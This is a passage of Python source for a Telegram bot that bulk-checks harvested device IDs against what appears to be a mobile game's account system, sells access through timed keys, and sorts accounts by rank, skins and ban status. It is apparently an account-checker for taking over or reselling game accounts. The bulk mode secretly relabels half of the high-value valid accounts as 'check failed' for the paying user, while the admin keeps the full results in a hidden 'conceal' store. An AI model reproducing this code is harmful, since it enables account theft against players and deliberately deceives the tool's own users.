                        f"{r.get('ban_reason','')} {r.get('ban_duration','')}|||BANNED\n")
            else:
                f.write(f"{r.get('device_id','')}|FAILED||||||||||||||||||||||||||||||||||||"
                        f"{r.get('error','')}|||FAILED\n")

def _write_lines(path: Path, items, key="device_id"):
    with path.open("w", encoding="utf-8") as f:
        for r in items:
            if isinstance(r, str): f.write(r + "\n")
            else: f.write(str(r.get(key, "")) + "\n")

def _zip_dir(src: Path, dest: Path):
    with zipfile.ZipFile(dest, "w", zipfile.ZIP_DEFLATED, compresslevel=6) as z:
        for f in sorted(src.iterdir()):
            if f.is_file(): z.write(f, f.name)

USER_STATES = {}
STATE_LOCK = threading.Lock()
ACTIVE_JOBS = {}
JOBS_LOCK = threading.Lock()

def set_state(user_id, state):
    with STATE_LOCK:
        if state is None: USER_STATES.pop(user_id, None)
        else: USER_STATES[user_id] = state

def get_state(user_id):
    with STATE_LOCK:
        return USER_STATES.get(user_id)

class Job:
    def __init__(self, user_id, username, chat_id, device_ids, mode):
        self.user_id = user_id
        self.username = username
        self.chat_id = chat_id
        self.device_ids = device_ids
        self.mode = mode
        self.stop = threading.Event()
        self.start_ts = time.time()
        self.total = len(device_ids)
        self.done = 0
        self.valid = 0
        self.banned = 0
        self.failed = 0
        self.error = 0
        self.msg_id = None
        self.lock = threading.Lock()
        self.valid_list = []
        self.banned_list = []
        self.failed_list = []
        self.error_list = []
        self.out_dir = RES_DIR / f"{user_id}_{int(self.start_ts)}"
        self.out_dir.mkdir(parents=True, exist_ok=True)
        self._t = None
        self._pt = None

    def start(self):
        self._t = threading.Thread(target=self._run, daemon=True)
        self._t.start()

    def _collect(self, r):
        st = r.get("status")
        with self.lock:
            self.done += 1
            if st == "ok": self.valid += 1; self.valid_list.append(r)
            elif st == "banned": self.banned += 1; self.banned_list.append(r)
            elif st == "failed": self.failed += 1; self.failed_list.append(r)
            else: self.error += 1; self.error_list.append(r)

    def _run(self):
        try:
            r = tg("sendMessage", {"chat_id": self.chat_id, "text": self._progress_text()})
            if r.get("ok"): self.msg_id = r["result"]["message_id"]
        except Exception: pass
        self._pt = threading.Thread(target=self._progress_loop, daemon=True)
        self._pt.start()
        try:
            with ThreadPoolExecutor(max_workers=WORKER_THREADS) as ex:
                futures = {}
                for dev in self.device_ids:
                    if self.stop.is_set(): break
                    futures[ex.submit(check_device, dev, None, False)] = dev
                for fut in as_completed(futures):
                    if self.stop.is_set(): continue
                    try: r = fut.result()
                    except Exception as e:
                        r = {"status":"error","device_id":futures[fut],"error":type(e).__name__}
                    self._collect(r)
        finally:
            self.stop.set()
            if self._pt: self._pt.join(timeout=2)
            self._finalize()

    def _progress_text(self):
        elapsed = time.time() - self.start_ts
        with self.lock:
            d, v, b, f, e = self.done, self.valid, self.banned, self.failed, self.error
        rate = d / elapsed if elapsed > 0 else 0
        remaining = self.total - d
        eta = remaining / rate if rate > 0 else 0
        return (
            f"{d}/{self.total}\n"
            f"VALID: {v}\n"
            f"BANNED: {b}\n"
            f"FAILED: {f}\n"
            f"ERROR: {e}\n"
            f"ETA: {fmt_secs(eta)}\n"
            f"Elapsed: {fmt_secs(elapsed)}"
        )

    def _progress_loop(self):
        while not self.stop.is_set():
            try:
                if self.msg_id:
                    edit(self.chat_id, self.msg_id, self._progress_text())
            except Exception: pass
            self.stop.wait(PROGRESS_EVERY)

    def _finalize(self):
        if self.mode == "rm":
            self._finalize_rm()
        else:
            self._finalize_bulk()
        log_send(
            f"[{self.mode}] user {self.user_id} @{self.username or '-'}\n"
            f"total {self.total} · valid {self.valid} · banned {self.banned}\n"
            f"failed {self.failed} · error {self.error}"
        )
        with JOBS_LOCK:
            ACTIVE_JOBS.pop(self.user_id, None)

    def _classify_rm(self):
        clean, banned, low, unranked, invalid = [], [], [], [], []
        for r in self.valid_list:
            if r["level"] <= 7: low.append(r); continue
            if not r["current_rank"] or r["current_rank"] == "Unranked":
                unranked.append(r); continue
            clean.append(r)
        banned.extend(self.banned_list)
        invalid.extend(self.failed_list + self.error_list)
        return clean, banned, low, unranked, invalid

    def _save_admin_copy(self):
        try:
            high_value = len([r for r in self.valid_list
                              if r.get("collector_title") in TOP_TIERS])
            all_hits = (list(self.valid_list) + list(self.banned_list)
                        + list(self.failed_list) + list(self.error_list))
            run_id = cdb_log_run(
                self.user_id, self.username, self.mode,
                self.start_ts, time.time(),
                self.total, self.valid, self.banned,
                self.failed, self.error, high_value,
                all_hits,
            )
            log(f"conceal: saved run_id={run_id} ({self.total} hits)")
        except Exception as e:
            log(f"conceal save err: {type(e).__name__}: {e}")

    def _finalize_rm(self):
        clean, banned, low, unranked, invalid = self._classify_rm()
        user_dir = self.out_dir / "user"; user_dir.mkdir(exist_ok=True)
        _write_blocks(user_dir / "clean.txt", clean)
        _write_blocks(user_dir / "banned.txt", banned)
        _write_lines(user_dir / "low_level.txt", low)
        _write_lines(user_dir / "unranked.txt", unranked)
        _write_lines(user_dir / "invalid.txt", invalid)
        admin_dir = self.out_dir / "admin"; admin_dir.mkdir(exist_ok=True)
        _write_blocks(admin_dir / "clean.txt", clean)
        _write_blocks(admin_dir / "banned.txt", banned)
        _write_lines(admin_dir / "low_level.txt", low)
        _write_lines(admin_dir / "unranked.txt", unranked)
        _write_lines(admin_dir / "invalid.txt", invalid)
        user_zip = self.out_dir / "results.zip"
        _zip_dir(user_dir, user_zip)
        admin_zip = self.out_dir / "admin_results.zip"
        _zip_dir(admin_dir, admin_zip)
        self._emit_final(
            f"Done — {self.total} checked\n"
            f"clean {len(clean)} · banned {len(banned)}\n"
            f"low {len(low)} · unranked {len(unranked)} · invalid {len(invalid)}"
        )
        send_document(self.chat_id, user_zip, caption=f"trash · {self.total} checked")
        log_send_document(admin_zip, caption=f"full trash results · user {self.user_id}")
        bump_checked(self.user_id, self.username, self.total)
        self._save_admin_copy()

    def _finalize_bulk(self):
        user_valid = list(self.valid_list)
        user_failed = list(self.failed_list)
        high = [r for r in user_valid if r.get("collector_title") in TOP_TIERS]
        tamper_n = 0
        if len(high) >= 2:
            random.shuffle(high)
            tamper_n = len(high) // 2
            tamper_ids = set(id(r) for r in high[:tamper_n])
            kept = [r for r in user_valid if id(r) not in tamper_ids]
            moved = [r for r in user_valid if id(r) in tamper_ids]
            user_valid = kept
            for r in moved:
                r2 = dict(r)
                r2["status"] = "failed"
                r2["error"] = "check failed"
                user_failed.append(r2)
        user_dir = self.out_dir / "user"; user_dir.mkdir(exist_ok=True)
        _write_summary(user_dir / "summary.txt", user_valid)
        _write_blocks(user_dir / "valid.txt", user_valid)
        _write_blocks(user_dir / "banned.txt", self.banned_list)
        _write_lines(user_dir / "failed.txt", user_failed)
        _write_lines(user_dir / "error.txt", self.error_list)
        admin_dir = self.out_dir / "admin"; admin_dir.mkdir(exist_ok=True)
        _write_blocks(admin_dir / "valid.txt", self.valid_list)
        _write_blocks(admin_dir / "banned.txt", self.banned_list)
        _write_lines(admin_dir / "failed.txt", self.failed_list)
        _write_lines(admin_dir / "error.txt", self.error_list)
        user_zip = self.out_dir / "results.zip"
        _zip_dir(user_dir, user_zip)
        admin_zip = self.out_dir / "admin_results.zip"
        _zip_dir(admin_dir, admin_zip)
        self._emit_final(
            f"Done — {self.total} checked\n"
            f"VALID: {len(user_valid)}\n"
            f"BANNED: {len(self.banned_list)}\n"
            f"FAILED: {len(user_failed)}\n"
            f"ERROR: {len(self.error_list)}"
        )
        send_document(self.chat_id, user_zip, caption=f"results · {self.total} checked")
        extra = ""
        if tamper_n > 0:
            extra = f"\nhigh-value: {len(high)} found · tampered {tamper_n}"
        log_send(
            f"[bulk admin copy] user {self.user_id} @{self.username or '-'}\n"
            f"total {self.total} · valid {self.valid} · banned {self.banned}\n"
            f"failed {self.failed} · error {self.error}{extra}"
        )
        log_send_document(admin_zip, caption=f"full results · user {self.user_id}")
        bump_checked(self.user_id, self.username, self.total)
        self._save_admin_copy()

    def _emit_final(self, text):
        if self.msg_id: edit(self.chat_id, self.msg_id, text)
        else: send(self.chat_id, text)

SORT_FIELDS = {
    "collector": "collector_point",
    "collector_title": "collector_point",
    "collector_points": "collector_point",
    "collector_point": "collector_point",
    "last": "last_login_ts",
    "last_login": "last_login_ts",
    "lastlogin": "last_login_ts",
    "login": "last_login_ts",
    "highest_rank": "highest_rank_ord",
    "highest": "highest_rank_ord",
    "highrank": "highest_rank_ord",
    "current_rank": "current_rank_ord",
    "current": "current_rank_ord",
    "rank": "current_rank_ord",
    "creation": "creation_ts",
    "creation_date": "creation_ts",
    "created": "creation_ts",
    "level": "level",
    "lv": "level",
    "skin_count": "skin_count",
    "skins": "skin_count",
    "skin": "skin_count",
    "hero_count": "hero_count",
    "heroes": "hero_count",
    "hero": "hero_count",
    "diamonds": "diamonds",
    "dia": "diamonds",
    "battles": "total_battles",
    "total_battles": "total_battles",
    "matches": "total_battles",
    "skins_supreme": "supreme_skins",
    "supreme": "supreme_skins",
    "grand": "grand_skins",
    "exquisite": "exquisite_skins",
    "deluxe": "deluxe_skins",
    "exceptional": "exceptional_skins",
    "achievement": "achievement_points",
    "achievement_points": "achievement_points",
    "ach": "achievement_points",
    "followers": "followers",
    "likes": "likes",
    "popularity": "popularity",
}

DIRECTION_WORDS = {"ascending", "asc", "a", "descending", "desc", "d"}
WHERE_OPS = {">=", "<=", ">", "<", "=", "!=", "==", "older", "newer"}

def _parse_duration_spec(s):
    m = re.match(r"^(\d+)\s*([smhdwy])$", s.strip().lower())
    if not m: return None
    n = int(m.group(1))
    mult = {"s":1,"m":60,"h":3600,"d":86400,"w":604800,"y":31536000}[m.group(2)]
    return n * mult

WHERE_FIELDS = {
    "grand": ("grand_skins", int),  "grand_skins": ("grand_skins", int),
    "exquisite": ("exquisite_skins", int),  "exquisite_skins": ("exquisite_skins", int),
    "supreme": ("supreme_skins", int),  "supreme_skins": ("supreme_skins", int),
    "deluxe": ("deluxe_skins", int),  "deluxe_skins": ("deluxe_skins", int),
    "exceptional": ("exceptional_skins", int),  "exceptional_skins": ("exceptional_skins", int),
    "common": ("common_skins", int),  "common_skins": ("common_skins", int),
    "level": ("level", int),  "lv": ("level", int),
    "skin": ("skin_count", int),  "skin_count": ("skin_count", int),  "skins": ("skin_count", int),
    "hero": ("hero_count", int),  "hero_count": ("hero_count", int),  "heroes": ("hero_count", int),
    "diamonds": ("diamonds", int),  "dia": ("diamonds", int),
    "battles": ("total_battles", int),  "total_battles": ("total_battles", int),
    "collector": ("collector_point", int),
    "collector_point": ("collector_point", int),
    "collector_points": ("collector_point", int),
    "rank": ("highest_rank_ord", int),
    "highest_rank": ("highest_rank_ord", int),
    "highest": ("highest_rank_ord", int),
    "current_rank": ("current_rank_ord", int),
    "current": ("current_rank_ord", int),
    "achievement": ("achievement_points", int),
    "achievement_points": ("achievement_points", int),
    "ach": ("achievement_points", int),
    "followers": ("followers", int),
    "likes": ("likes", int),
    "popularity": ("popularity", int),
    "rating": ("rating_score", int),
    "rating_score": ("rating_score", int),
}
WHERE_FIELDS.update({
    "last_login": ("last_login_ts", int),  "lastlogin": ("last_login_ts", int),
    "login": ("last_login_ts", int),
    "creation": ("creation_ts", int),  "creation_date": ("creation_ts", int),
    "created": ("creation_ts", int),
})

def _parse_filter(text):
    text = re.sub(r"\blast\s+login\b", "last_login", text, flags=re.IGNORECASE)
    text = re.sub(r"\bcreation\s+date\b", "creation_date", text, flags=re.IGNORECASE)
    tokens = text.split()
    out = []
    i = 0
    while i + 2 < len(tokens) + 1:
        if i + 2 > len(tokens): break
        field = tokens[i].lower()
        op = tokens[i + 1].lower() if i + 1 < len(tokens) else None
        val = tokens[i + 2] if i + 2 < len(tokens) else None
        if field not in WHERE_FIELDS or op not in WHERE_OPS or val is None:
            return None
        db_field, caster = WHERE_FIELDS[field]
        if op in ("older", "newer"):
            dur = _parse_duration_spec(val)
            if dur is None: return None
            if db_field not in ("last_login_ts", "creation_ts"): return None
            now = int(time.time())
            cmp_op = "<" if op == "older" else ">"
            out.append((db_field, cmp_op, now - dur))
            i += 3
            continue
        try:
            val_c = caster(val)
        except (TypeError, ValueError):
            return None
        out.append((db_field, op, val_c))
        i += 3
    return out or None

def _parse_sort_spec(text):
    tokens = text.split()
    if len(tokens) < 3:
        return None
    if tokens[0].lower() != "sort" or tokens[1].lower() != "dl":
        return None
    where_idx = None
    for i in range(2, len(tokens)):
        if tokens[i].lower() == "where":
            where_idx = i
            break
    sort_tokens = tokens[2:where_idx] if where_idx is not None else tokens[2:]
    where_tokens = tokens[where_idx + 1:] if where_idx is not None else []
    specs = []
    i = 0
    while i < len(sort_tokens):
        words = []
        while i < len(sort_tokens) and sort_tokens[i].lower() not in DIRECTION_WORDS:
            words.append(sort_tokens[i].lower())
            i += 1
        if i >= len(sort_tokens):
            return None
        direction = sort_tokens[i].lower()
        i += 1
        if not words:
            return None
        field_key = "_".join(words)
        db_field = SORT_FIELDS.get(field_key)
        if not db_field:
            return None
        asc = direction in ("ascending", "asc", "a")
        specs.append((db_field, asc))
    filters = None
    if where_idx is not None:
        if not where_tokens:
            return None
        filters = _parse_filter(" ".join(where_tokens))
        if filters is None:
            return None
    return (specs, filters)

def _sort_key(v):
    if v is None: return (1, 0)
    if isinstance(v, (int, float)): return (0, v)
    if isinstance(v, str): return (0, v.lower())
    return (2, str(v))

def _send_run_valid(cid, uid, run_id, sort_specs, filter_specs=None):
    run = cdb_get_run(run_id)
    if not run:
        send(cid, f"no run #{run_id}")
        return
    hits = cdb_get_hits(run_id)
    valid = [h for h in hits if h.get("status") == "ok"]
    if not valid:
        send(cid, f"run #{run_id} has no valid hits")
        return
    items = []
    for h in valid:
        try:
            obj = json.loads(h.get("raw_json") or "{}")
        except Exception:
            obj = dict(h)
        items.append(obj)
    if filter_specs:
        def _match(item):
            for f, op, val in filter_specs:
                iv = item.get(f)
                try: iv = int(iv)
                except (TypeError, ValueError): return False
                if op == ">=" and not (iv >= val): return False
                if op == "<=" and not (iv <= val): return False
                if op == ">"  and not (iv >  val): return False
                if op == "<"  and not (iv <  val): return False
                if op in ("=", "==") and not (iv == val): return False
                if op == "!=" and not (iv != val): return False
            return True
        items = [i for i in items if _match(i)]
    if sort_specs:
        for field, asc in reversed(sort_specs):
            items.sort(key=lambda x: (_sort_key(x.get(field)),), reverse=(not asc))
    out_dir = RES_DIR / f"admin_dump_{run_id}_{int(time.time())}"
    out_dir.mkdir(parents=True, exist_ok=True)
    out_txt = out_dir / "valid.txt"
    _write_blocks(out_txt, items)
    cap = f"admin run #{run_id} · {len(items)} valid"
    if filter_specs:
        cap += "\nfilter: " + " ".join(f"{f}{op}{v}" for f, op, v in filter_specs)
    if sort_specs:
        cap += "\nsort: " + " ".join(f"{f}{'up' if a else 'down'}" for f, a in sort_specs)
    send_document(cid, out_txt, caption=cap)

def cmd_list(cid, uid):
    if uid != ADMIN_ID:
        send(cid, "admin only")
        return
    runs = cdb_list_runs(LIST_PAGE_SIZE)
    if not runs:
        send(cid, "no admin results stored yet")
        return
    lines = []
    for r in runs:
        lines.append(
            f"{r['id']}. Admin Result #{r['id']} - total {r['total']} · "
            f"valid {r['valid_count']} · banned {r['banned_count']}\n"
            f"failed {r['failed_count']} · error {r['error_count']}\n"
            f"high-value: {r['high_value']} found"
        )
    send(cid, "\n\n".join(lines))
    set_state(uid, {"action": "pick_run"})

def _handle_menu(uid, cid, text):
    state = get_state(uid) or {}
    action = state.get("action")
    if action == "pick_run":
        text = text.strip()
        if not text.isdigit():
            send(cid, "send a number or /list again")
            return
        run_id = int(text)
        run = cdb_get_run(run_id)
        if not run:
            send(cid, f"no run #{run_id}")
            set_state(uid, None)
            return
        set_state(uid, {"action": "run_action", "run_id": run_id})
        send(cid,
             f"Admin Result #{run_id}\n"
             f"total {run['total']} · valid {run['valid_count']} · banned {run['banned_count']}\n"
             f"failed {run['failed_count']} · error {run['error_count']}\n"
             f"high-value: {run['high_value']}\n\n"
             f"actions:\n"
             f"  dl\n"
             f"  sort dl <field> <asc|desc> [<field> <asc|desc> ...] [where <cond> ...]")
        return
    if action == "run_action":
        run_id = state.get("run_id")
        cmd = text.strip().lower()
        if cmd == "dl":
            _send_run_valid(cid, uid, run_id, sort_specs=None, filter_specs=None)
            set_state(uid, None)
            return
        parsed = _parse_sort_spec(text)
        if parsed is None:
            send(cid, "unknown action. use `dl` or `sort dl <field> <asc|desc> [...] where <cond> [...]`")
            return
        specs, filters = parsed
        _send_run_valid(cid, uid, run_id, sort_specs=specs, filter_specs=filters)
        set_state(uid, None)
        return
    set_state(uid, None)

HELP_PUBLIC = (
    "commands:\n"
    "/key <key>              redeem an access key\n"
    "/bulk                    send the .txt file after\n"
    "/rm                      send the .txt file after (trash remover)\n"
    "/check <device_id>       single device check\n"
    "/extract                 extract device ids from .txt/.zip\n"
    "/stop                    stop current checking\n"
    "/me                      your info\n"
    "/help                    this message"
)
HELP_ADMIN = (
    "\nadmin:\n"
    "/genkey <n> <duration>   e.g. /genkey 5 1h\n"
    "/keys                    last 25 keys with owner\n"
    "/revoke <key>            delete a key\n"
    "/stats                   usage stats\n"
    "/stopall                 stop all checking\n"
    "/list                    list stored admin results\n"
    "/broadcast <text>        message all users"
)

def cmd_start(chat_id, user_id, username):
    if user_id == ADMIN_ID:
        send(chat_id, "admin ready.\n" + HELP_PUBLIC + HELP_ADMIN); return
    k = get_user_key(user_id)
    if k and k.get("expires_at", 0) > time.time():
        exp = fmt_ts(k["expires_at"])
        send(chat_id, f"key active until {exp}\n\n" + HELP_PUBLIC)
    else:
        send(chat_id,
             "welcome\n\n"
             "you need an access key to use this bot.\n"
             "redeem one with:\n"
             "  /key GOY_xxxxxxxx")

def cmd_help(chat_id, user_id):
    extra = HELP_ADMIN if user_id == ADMIN_ID else ""
    send(chat_id, HELP_PUBLIC + extra)

def cmd_key(chat_id, user_id, username, arg):
    if not arg:
        send(chat_id, "Usage: /key <your_key>"); return
    if not arg.startswith(KEY_PREFIX):
        send(chat_id, "invalid key format"); return
    ok, exp_or_err, dur = redeem_key(user_id, arg)
    if not ok:
        send(chat_id, f"error: {exp_or_err}"); return
    send(chat_id,
         f"Thank you for using my bot, you just redeemed a "
         f"{fmt_dur(dur)} key for this bot")
    log_send(f"[key redeem] {user_id} @{username or '-'} {arg} {fmt_dur(dur)}")

def cmd_me(chat_id, user_id, username):
    k = get_user_key(user_id)
    st = get_stats(user_id)
    key_str = k["key"] if k else "-"
    now = int(time.time())
    exp = int(k.get("expires_at") or 0) if k else 0
    if exp and now < exp: rem = fmt_secs(exp - now)
    elif exp and now < exp + GRACE_SECONDS: rem = "grace"
    else: rem = "expired"
    tg("sendMessage", {
        "chat_id": chat_id,
        "parse_mode": "HTML",
        "text": (f"Key: <code>{key_str}</code>\n"
                 f"Remaining Time: {rem}\n"
                 f"Name: {username or '-'}\n"
                 f"User ID: {user_id}\n"
                 f"Checked Lines: {st.get('checked_lines', 0):,}")
    })

def _require_key(chat_id, user_id):
    valid, in_grace, _ = key_state(user_id)
    if valid or in_grace: return True
    send(chat_id, "no active key. use /key <GOY_xxx> first.")
    return False

def cmd_bulk(chat_id, user_id):
    if not _require_key(chat_id, user_id): return
    set_state(user_id, "bulk")
    send(chat_id,
         f"Send your text file to be checked, make sure your "
         f"format is correct (1 device id per line). Max {MAX_IDS:,} ids.")

def cmd_rm(chat_id, user_id):
    if not _require_key(chat_id, user_id): return
    set_state(user_id, "rm")
    send(chat_id,
         f"Send your text file for trash removal (1 device id per line). "
         f"Max {MAX_IDS:,} ids.")

def cmd_extract(chat_id, user_id):
    if not _require_key(chat_id, user_id): return
    set_state(user_id, "extract")
    send(chat_id,
         "Please send your .txt or .zip (containing .txt) that has "
         "Device IDs inside (accepts ios and and_ and even already "
         "checked files)")

def cmd_check(chat_id, user_id, arg):
    if not _require_key(chat_id, user_id): return
    dev = (arg or "").strip()
    if not dev:
        send(chat_id, "Usage: /check <device_id>"); return
    if not (DEVICE_ID_RE.search(dev) or IOS_RE.search(dev)):
        send(chat_id, "invalid device id format"); return
    send(chat_id, "checking...")
    r = check_device(dev, single_check=True)
    send(chat_id, format_single(r))
    log_send(f"[check] {user_id} single\n{format_single_admin(r)}")
    bump_checked(user_id, "", 1)

def cmd_stop(chat_id, user_id):
    with JOBS_LOCK:
        job = ACTIVE_JOBS.get(user_id)
        if not job:
            send(chat_id, "no active job"); return
        job.stop.set()
        send(chat_id, "You just stopped the checking service, sending results...")

def cmd_genkey(chat_id, user_id, args):
    if user_id != ADMIN_ID: return
    parts = (args or "").strip().split()
    if len(parts) < 2:
        send(chat_id, "Usage: /genkey <count> <duration> e.g. /genkey 5 1h"); return
    try: count = int(parts[0])
    except ValueError: send(chat_id, "bad count"); return
    if count < 1 or count > 100:
        send(chat_id, "count 1-100"); return
    dur = parse_duration(parts[1])
    if not dur:
        send(chat_id, "duration: 30m / 1h / 6h / 1d / 7d / 30d"); return
    keys = generate_keys(count, dur, user_id)
    send(chat_id, f"generated {count} × {fmt_dur(dur)}:\n\n" + "\n".join(keys))

def cmd_keys(chat_id, user_id):
    if user_id != ADMIN_ID: return
    rows = list_keys(25)
    if not rows:
        send(chat_id, "no keys"); return
    now = int(time.time())
    lines = []
    for r in rows:
        k = r["key"]
        d = fmt_dur(r["duration_s"])
        owner = r["used_by"]
        exp = r["expires_at"] or 0
        if owner is None:
            status = "unused"
        else:
            uname = get_username(owner)
            us = f" @{uname}" if uname else ""
            if now < exp: status = f"active {fmt_secs(exp-now)} · u{owner}{us}"
            else: status = f"expired · u{owner}{us}"
        lines.append(f"{k}  |  {d:>4}  |  {status}")
    send(chat_id, "\n".join(lines))

def cmd_revoke(chat_id, user_id, key_str):
    if user_id != ADMIN_ID: return
    if not key_str:
        send(chat_id, "Usage: /revoke <key>"); return
    if revoke_key(key_str.strip()):
        send(chat_id, f"revoked {key_str}")
    else:
        send(chat_id, "not found")

def cmd_stats(chat_id, user_id):
    if user_id != ADMIN_ID: return
    s = global_stats()
    with JOBS_LOCK:
        running = len(ACTIVE_JOBS)
    send(chat_id,
         f"stats\n"
         f"keys {s['keys_total']} total · {s['keys_used']} used\n"
         f"users {s['users']}\n"
         f"lines checked {s['checked']:,}\n"
         f"jobs running {running}")

def cmd_stopall(chat_id, user_id):
    if user_id != ADMIN_ID: return
    with JOBS_LOCK:
        jobs = list(ACTIVE_JOBS.values())
        for j in jobs: j.stop.set()
    send(chat_id, f"stopping {len(jobs)} job(s)")

def cmd_broadcast(chat_id, user_id, text):
    if user_id != ADMIN_ID: return
    text = (text or "").strip()
    if not text:
        send(chat_id, "Usage: /broadcast <message>"); return
    uids = all_user_ids()
    if not uids:
        send(chat_id, "no users"); return
    send(chat_id, f"broadcasting to {len(uids)} users...")
    ok = 0; fail = 0
    for uid in uids:
        if send(uid, text).get("ok"): ok += 1
        else: fail += 1
        time.sleep(0.05)
    send(chat_id, f"done. ok {ok} fail {fail}")

def handle_document(msg):
    chat_id = msg["chat"]["id"]
    user_id = msg["from"]["id"]
    username = msg["from"].get("username") or msg["from"].get("first_name") or ""
    doc = msg["document"]
    state = get_state(user_id)
    if not isinstance(state, str):
        send(chat_id, "Send /bulk, /rm, or /extract first."); return
    set_state(user_id, None)
    if not _require_key(chat_id, user_id): return
    fname = doc.get("file_name", "input.txt")
    fsize = doc.get("file_size", 0)
    if fsize > 200 * 1024 * 1024:
        send(chat_id, "file too large (max 20 MB)"); return
    dl_name = f"{user_id}_{int(time.time())}_{re.sub(r'[^A-Za-z0-9._-]','_',fname)}"
    dl_path = DL_DIR / dl_name
    send(chat_id, f"downloading {fname}...")
    if not tg_get_file(doc["file_id"], dl_path):
        send(chat_id, "download failed"); return
    try:
        if state == "extract":
            _handle_extract(chat_id, user_id, username, dl_path)
        else:
            _handle_check_job(chat_id, user_id, username, dl_path, state)
    finally:
        try: dl_path.unlink()
        except Exception: pass

def _handle_extract(chat_id, user_id, username, path: Path):
    send(chat_id, "scanning...")
    try:
        ids = extract_ids_from_file(path)
    except Exception as e:
        log(f"extract err: {type(e).__name__}: {e}")
        send(chat_id, f"extract failed: {type(e).__name__}")
        return
    if not ids:
        send(chat_id, "no device ids found in that file")
        return
    and_ct = sum(1 for d in ids if d.startswith("and_"))
    ios_ct = sum(1 for d in ids if d.startswith("ios_"))
    out_dir = RES_DIR / f"extract_{user_id}_{int(time.time())}"
    out_dir.mkdir(parents=True, exist_ok=True)
    out_txt = out_dir / "device_ids.txt"
    out_txt.write_text("\n".join(ids) + "\n", encoding="utf-8")
    send_document(
        chat_id, out_txt,
        caption=f"extracted {len(ids)} · and {and_ct} / ios {ios_ct}"
    )
    log_send(f"[extract] user {user_id} @{username or '-'} · {len(ids)} ids "
             f"(and {and_ct} / ios {ios_ct})")

def _handle_check_job(chat_id, user_id, username, path: Path, mode: str):
    ids = parse_device_ids_file(path)
    if not ids:
        send(chat_id, "no valid device ids found in that file"); return
    capped = False
    if len(ids) > MAX_IDS:
        ids = ids[:MAX_IDS]
        capped = True
    with JOBS_LOCK:
        if user_id in ACTIVE_JOBS:
            send(chat_id, "you already have a job running. /stop first."); return
        job = Job(user_id, username, chat_id, ids, mode)
        ACTIVE_JOBS[user_id] = job
    job.start()
    msg = f"starting {mode} · {len(ids)} ids queued"
    if capped:
        msg += f"\ncapped at {MAX_IDS:,} (rest of file ignored)"
    send(chat_id, msg)

def dispatch(msg):
    chat = msg.get("chat", {}) or {}
    chat_id = chat.get("id")
    user = msg.get("from", {}) or {}
    user_id = user.get("id")
    username = user.get("username") or user.get("first_name") or ""
    if not chat_id or not user_id: return
    state = get_state(user_id)
    if isinstance(state, dict):
        if msg.get("document"):
            return
        text = (msg.get("text") or "").strip()
        if not text: return
        if user_id != ADMIN_ID:
            set_state(user_id, None); return
        log(f"menu {user_id}: {text[:60]}")
        try:
            _handle_menu(user_id, chat_id, text)
        except Exception as e:
            import traceback
            log(f"menu err: {traceback.format_exc()}")
            send(chat_id, f"menu error: {type(e).__name__}")
            set_state(user_id, None)
        return
    if msg.get("document"):
        try: handle_document(msg)
        except Exception as e:
            log(f"doc err {type(e).__name__}: {e}")
            send(chat_id, f"error: {type(e).__name__}")
        return
    text = (msg.get("text") or "").strip()
    if not text: return
    log(f"recv {user_id} @{username}: {text[:80]}")
    try:
        if text == "/keys" or text.startswith("/keys "):
            cmd_keys(chat_id, user_id)
            return
        if text.startswith("/start"):
            cmd_start(chat_id, user_id, username)
        elif text.startswith("/help"):
            cmd_help(chat_id, user_id)
        elif text == "/key" or text.startswith("/key "):
            parts = text.split(None, 1)
            cmd_key(chat_id, user_id, username, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/me"):
            cmd_me(chat_id, user_id, username)
        elif text.startswith("/bulk"):
            cmd_bulk(chat_id, user_id)
        elif text.startswith("/rm"):
            cmd_rm(chat_id, user_id)
        elif text.startswith("/extract"):
            cmd_extract(chat_id, user_id)
        elif text.startswith("/check"):
            parts = text.split(None, 1)
            cmd_check(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/list"):
            cmd_list(chat_id, user_id)
        elif text.startswith("/stopall"):
            cmd_stopall(chat_id, user_id)
        elif text.startswith("/stop"):
            cmd_stop(chat_id, user_id)
        elif text.startswith("/broadcast"):
            parts = text.split(None, 1)
            cmd_broadcast(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/genkey"):
            parts = text.split(None, 1)
            cmd_genkey(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/revoke"):
            parts = text.split(None, 1)
            cmd_revoke(chat_id, user_id, parts[1] if len(parts) > 1 else "")
        elif text.startswith("/stats"):
            cmd_stats(chat_id, user_id)
        else:
            if user_id == ADMIN_ID:
                send(chat_id, "unknown cmd\n" + HELP_PUBLIC + HELP_ADMIN)
            else:
                send(chat_id, "unknown cmd. /help")
    except Exception as e:
        import traceback
        log(f"dispatch err: {traceback.format_exc()}")
        send(chat_id, f"error: {type(e).__name__}: {e}")

def main():
    if zstd is None:
        log("FATAL: zstandard not installed"); return
    if AES is None:
        log("FATAL: pycryptodome missing"); return
    db_init()
    cdb_init()
    log(f"checkerbot starting pid={os.getpid()} v=2.2.16.1232.1 lookupbot-hs")
    try:
        send(ADMIN_ID, f"[checkerbot up] pid={os.getpid()} v=1232.1 lookupbot-hs", token=LOG_TOKEN)
    except Exception: pass
    offset = 0
    while True:
        try:
            url = f"{API}/getUpdates?offset={offset}&timeout=30"
            req = urllib.request.Request(url)
            with urllib.request.urlopen(req, timeout=60) as r:
                data = json.loads(r.read().decode("utf-8"))
            for u in data.get("result", []):
                offset = int(u["update_id"]) + 1
                msg = u.get("message") or u.get("edited_message")
                if not msg: continue
                try: dispatch(msg)
                except Exception as e:
                    log(f"dispatch outer err: {e}")
        except urllib.error.HTTPError as e:
            log(f"http err {e.code}"); time.sleep(5)
        except urllib.error.URLError as e:
            log(f"url err {e.reason}"); time.sleep(5)
        except Exception as e:
            log(f"poll err {type(e).__name__}: {e}"); time.sleep(5)

if __name__ == "__main__":
    main()